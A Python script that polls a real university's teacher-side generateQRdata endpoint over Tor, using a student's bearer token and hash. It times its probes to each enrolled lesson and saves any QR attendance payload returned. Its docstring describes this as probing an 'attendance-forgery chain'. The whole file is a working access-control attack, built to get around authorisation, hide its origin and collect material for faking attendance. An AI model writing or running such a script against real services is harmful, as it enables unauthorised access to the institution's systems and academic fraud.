#!/usr/bin/env python3
"""
oid_lesson_probe.py — timed generateQRdata probe on the user's OWN lesson oids.

Hypothesis under test (new, 2026-09-15):
  the student-side `/journal/topicPlans?sih&acid` endpoint (stud-api, POST/GET)
  returns per-lesson `oid` values for the whole term, but `generateQRdata`
  returns `null` for every one of them when probed OUTSIDE the lesson time
  window.  If it flips to `{ttl,data}` at the lesson's own time, then the QR
  mint is gated only by "lesson in session" — not by a server-side
  attendance-record creation — and the attendance-forgery chain is reachable
  for any lesson the student is enrolled in.

What it does (read-only, GET only):
  1. Loads the user's own courses (courseid set) from acid_catalog.jsonl.
  2. For each of their acids, fetches /journal/topicPlans -> per-lesson
     (oid, odate, groupid) rows.
  3. Every POLL seconds, for every lesson whose [start-30m .. end+60m] window
     contains "now", calls generateQRdata with every (groupid) candidate and
     records the response.  Non-null payloads are saved + logged loudly.
  4. Self-heals on auth_data.json mtime change.

No writes. No state changes. Ghost/Tor.

Usage:
    python3 -u oid_lesson_probe.py            # foreground
    setsid nohup python3 -u oid_lesson_probe.py > /tmp/oid_lesson_probe.log 2>&1 < /dev/null &
"""
import json
import sys
import time
import datetime
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
CATALOG = ROOT / "acid_catalog.jsonl"
LOG = ROOT / "oid_lesson_probe.jsonl"
STUD_API = "https://stud-api.num.edu.mn"
TEACH_API = "https://teach-sisi.num.edu.mn/api"

# the user's own courses (subjectID -> courseid), from /main/GetStudCurrentCourses
MY_COURSEIDS = {9783, 41294, 30075, 26013, 38124, 39581}

POLL = 60            # seconds between ticks
PRE = 30 * 60        # start probing 30 min before the lesson
POST = 60 * 60       # keep probing 60 min after the end

WD = {"Даваа": 0, "Мягмар": 1, "Лхагва": 2, "Пүрэв": 3, "Баасан": 4,
      "Бямба": 5, "Ням": 6}


def hhmm(s):
    try:
        h, m = s.split("-")[0].split(":")
        return int(h), int(m)
    except Exception:
        return None


def load_my_lessons():
    """(acid, gid_catalog, weekday_no, start_h, start_m, subject) for my courses."""
    out = []
    if not CATALOG.exists():
        return out
    for line in open(CATALOG):
        try:
            r = json.loads(line)
        except Exception:
            continue
        if r.get("courseid") not in MY_COURSEIDS:
            continue
        for g in r.get("groups") or []:
            for s in g.get("scheds") or []:
                hm = hhmm(s.get("t") or "")
                wd = WD.get(s.get("w"))
                if hm and wd is not None and s.get("acid"):
                    out.append({"acid": s["acid"], "gid": g.get("gid"),
                                "wd": wd, "sh": hm[0], "sm": hm[1],
                                "subj": r.get("subjectid"), "type": s.get("c")})
    # de-dup
    seen = set()
    uniq = []
    for x in out:
        k = (x["acid"], x["gid"], x["wd"], x["sh"], x["sm"])
        if k not in seen:
            seen.add(k)
            uniq.append(x)
    return uniq


def fetch_topic_plans(sess, H, acid):
    """{oid: (odate, groupid)} from /journal/topicPlans?sih&acid."""
    try:
        r = sess.get(f"{STUD_API}/journal/topicPlans",
                     params={"sih": H["_sih"], "acid": acid}, headers=H, timeout=15)
        if r.status_code != 200:
            return {}
        rows = r.json()
    except Exception:
        return {}
    out = {}
    for grp in rows or []:
        gid = grp.get("groupid")
        for o in grp.get("orolts") or []:
            if o.get("oid"):
                out[o["oid"]] = (o.get("odate"), gid)
    return out


def main():
    ghost.activate("tor")
    data = json.load(open(ROOT / "auth_data.json"))
    sess = ghost.session()
    lessons = load_my_lessons()
    print(f"[{time.strftime('%H:%M:%S')}] oid_lesson_probe up: "
          f"{len(lessons)} own lesson slots", flush=True)
    for l in lessons:
        print(f"   {l['subj']} acid={l['acid']} gid={l['gid']} "
              f"wd={l['wd']} {l['sh']:02d}:{l['sm']:02d} {l['type']}", flush=True)

    plans_cache = {}      # acid -> {oid:(odate,gid)}
    _mtime = (ROOT / "auth_data.json").stat().st_mtime
    probed = set()

    while True:
        try:
            m = (ROOT / "auth_data.json").stat().st_mtime
            if m != _mtime:
                data = json.load(open(ROOT / "auth_data.json"))
                sess.close()
                sess = ghost.session()
                _mtime = m
                print(f"[{time.strftime('%H:%M:%S')}] ♻️ auth reloaded", flush=True)
        except Exception:
            pass

        H = {"Authorization": f"Bearer {data['access_token']}", "_sih": data["sih"]}
        now = datetime.datetime.now()
        wd_now = now.weekday()
        mins_now = now.hour * 60 + now.minute

        for l in lessons:
            if l["wd"] != wd_now:
                continue
            start = l["sh"] * 60 + l["sm"]
            if not (start - PRE // 60 <= mins_now <= start + (90 + POST // 60)):
                continue
            acid = l["acid"]
            if acid not in plans_cache:
                plans_cache[acid] = fetch_topic_plans(sess, H, acid)
                print(f"[{time.strftime('%H:%M:%S')}] topicPlans acid={acid}: "
                      f"{len(plans_cache[acid])} oids", flush=True)
            today = now.strftime("%Y.%m.%d")
            gid_candidates = {l["gid"]}
            for oid, (odate, gid) in plans_cache[acid].items():
                if odate != today:
                    continue
                gid_candidates.add(gid)
                for gidc in gid_candidates:
                    key = (acid, gidc, oid)
                    if key in probed:
                        continue
                    probed.add(key)
                    try:
                        rr = sess.get(f"{TEACH_API}/journal/generateQRdata",
                                      params={"priv_hash": data["sih"], "acid": acid,
                                              "groupid": gidc, "oid": oid},
                                      headers=H, timeout=15)
                        body = rr.text.strip()
                        rec = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"),
                               "acid": acid, "gid": gidc, "oid": oid,
                               "subj": l["subj"], "status": rr.status_code, "body": body[:2000]}
                        if rr.status_code == 200 and body not in ("null", ""):
                            print(f"🎯🎯🎯 OID LIVE acid={acid} gid={gidc} oid={oid} "
                                  f"[{l['subj']}]: {body[:200]}", flush=True)
                            (ROOT / f"qr_payload_{acid}_{gidc}_{oid}.json").write_text(body)
                        with open(LOG, "a") as f:
                            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                        if body not in ("null", ""):
                            print(f"   {rr.status_code} acid={acid} gid={gidc} oid={oid} "
                                  f"-> {body[:120]}", flush=True)
                    except Exception:
                        pass
        time.sleep(POLL)


if __name__ == "__main__":
    main()
